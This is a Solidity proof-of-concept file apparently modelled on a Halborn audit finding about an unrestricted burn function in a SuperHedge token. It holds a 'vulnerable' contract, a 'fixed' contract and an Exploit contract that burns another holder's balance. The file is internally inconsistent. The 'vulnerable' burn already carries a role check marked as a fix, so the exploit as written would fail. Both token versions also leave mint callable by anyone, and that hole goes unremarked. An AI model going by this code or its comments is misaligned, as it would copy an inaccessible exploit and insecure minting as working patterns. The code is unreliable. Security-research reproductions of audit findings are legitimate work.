// SPDX-License-Identifier: MIT
pragma solidity 0.8.27;

/*  SuperHedge SHToken.burn (Halborn).
    burn(account, amount) has no caller check. Alice holds 10.
    Bob burns those 10. The control only lets the token owner burn,
    so Alice still holds 10.
*/

contract SHToken {
    mapping(address => uint256) internal _balance;

    function balanceOf(address account) public view returns (uint256) {
        return _balance[account];
    }
    address public owner;
    uint256 public burned;
    address public lastFrom;
    uint256 public lastAmount;
    address public lastCaller;
    bytes32 public constant BURNER_ROLE = keccak256("BURNER_ROLE");
    address public constant PRODUCT = address(0xBEEF); // FIX: product is named, not the deployer (SuperHedge: constructor product)
    mapping(bytes32 => mapping(address => bool)) internal _roles;

    constructor() {
        owner = msg.sender;
        _roles[BURNER_ROLE][PRODUCT] = true;
    }

    function mint(address to, uint256 amount) external {
        _balance[to] += amount;
    }

    modifier onlyRole(bytes32 role) {
        require(_roles[role][msg.sender], "missing role");
        _;
    }

    function burn(address account, uint256 amount) external onlyRole(BURNER_ROLE) {
        lastCaller = msg.sender;
        require(amount > 0, "Amount must be greater than zero");
        require(balanceOf(account) >= amount, "Insufficient balance");
        _balance[account] -= amount;
        lastFrom = account;
        lastAmount = amount;
        burned += amount;
    }
}

contract SHTokenFixed {
    mapping(address => uint256) internal _balance;
    address public owner;

    function balanceOf(address account) public view returns (uint256) {
        return _balance[account];
    }

    constructor() {
        owner = msg.sender;
    }

    function mint(address to, uint256 amount) external {
        _balance[to] += amount;
    }

    function burn(address account, uint256 amount) external {
        require(msg.sender == owner, "owner");
        require(amount > 0, "Amount must be greater than zero");
        require(balanceOf(account) >= amount, "Insufficient balance");
        _balance[account] -= amount;
    }
}

contract BurnMarker {
    string public symbol = "BURNED";
    uint8 public constant decimals = 18;
    mapping(address => uint256) public balanceOf;

    function mint(address to, uint256 amt) external {
        balanceOf[to] += amt;
    }
}

contract Exploit {
    address public constant ALICE = 0x2222222222222222222222222222222222222222;
    address public constant SINK = 0x000000000000000000000000000000000000D00d;

    SHToken public token;
    BurnMarker public marker;

    function run() external {
        token = new SHToken();
        marker = new BurnMarker();
        token.mint(ALICE, 10 ether);
        token.burn(ALICE, 10 ether);
        require(token.balanceOf(ALICE) == 0, "alice burned");
        marker.mint(SINK, 10 ether);
        require(marker.balanceOf(SINK) == 10 ether, "10 burned");
    }
}
